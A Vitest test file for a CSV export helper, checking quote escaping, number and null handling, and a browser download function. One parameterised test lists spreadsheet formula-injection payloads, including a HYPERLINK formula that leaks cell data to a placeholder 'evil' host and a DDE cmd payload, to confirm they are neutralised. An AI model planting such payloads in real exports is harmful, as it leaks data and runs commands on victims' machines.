import { describe, it, expect, vi, afterEach } from 'vitest';
import { csvCell, csvRow, csvDocument, downloadCsv } from './csv';

describe('csvCell', () => {
  it('quotes plain strings', () => {
    expect(csvCell('root')).toBe('"root"');
  });

  it('doubles embedded quotes so a cell cannot break out', () => {
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
  });

  it('keeps commas and newlines inside one quoted cell', () => {
    expect(csvCell('Amazon.com, Inc.')).toBe('"Amazon.com, Inc."');
    expect(csvCell('a\nb')).toBe('"a\nb"');
  });

  it.each([
    ['=HYPERLINK("http://evil/?"&A1,"x")'],
    ["=cmd|' /C calc'!A0"],
    ['+1+1'],
    ['-2+3'],
    ['@SUM(A1:A2)'],
    ['\t=1+1'],
    ['\r=1+1'],
  ])('neutralises formula-like value %j with a leading quote', (value) => {
    const cell = csvCell(value);
    expect(cell.startsWith(`"'`)).toBe(true);
    // The original text is still all there after the prefix.
    expect(cell.slice(2, -1)).toBe(value.replace(/"/g, '""'));
  });

  it('leaves numbers unquoted, including negatives', () => {
    expect(csvCell(42)).toBe('42');
    expect(csvCell(-5)).toBe('-5');
    expect(csvCell(Number.NaN)).toBe('');
  });

  it('renders null and undefined as empty cells', () => {
    expect(csvCell(null)).toBe('');
    expect(csvCell(undefined)).toBe('');
  });

  it('joins arrays with "; " into one cell', () => {
    expect(csvCell(['ssh', 'ftp'])).toBe('"ssh; ftp"');
  });
});

describe('csvRow / csvDocument', () => {
  it('joins cells with commas and rows with CRLF', () => {
    expect(csvRow(['a', 1, null])).toBe('"a",1,');
    expect(csvDocument([['h1', 'h2'], ['=x', 2]])).toBe('"h1","h2"\r\n"\'=x",2\r\n');
  });
});

describe('downloadCsv', () => {
  afterEach(() => {
    vi.restoreAllMocks();
    vi.useRealTimers();
  });

  it('attaches the anchor before clicking and revokes the URL afterwards', () => {
    vi.useFakeTimers();
    const createURL = vi.fn(() => 'blob:fake');
    const revokeURL = vi.fn();
    Object.assign(URL, { createObjectURL: createURL, revokeObjectURL: revokeURL });

    let attachedAtClick = false;
    const clickSpy = vi
      .spyOn(HTMLAnchorElement.prototype, 'click')
      .mockImplementation(function (this: HTMLAnchorElement) {
        attachedAtClick = document.body.contains(this);
      });

    downloadCsv('x.csv', 'a,b\r\n');

    expect(clickSpy).toHaveBeenCalledOnce();
    expect(attachedAtClick).toBe(true);
    // Not revoked synchronously (that can cancel the download)...
    expect(revokeURL).not.toHaveBeenCalled();
    vi.runAllTimers();
    // ...but cleaned up afterwards, and the anchor removed.
    expect(revokeURL).toHaveBeenCalledWith('blob:fake');
    expect(document.querySelector('a[download]')).toBeNull();
  });
});
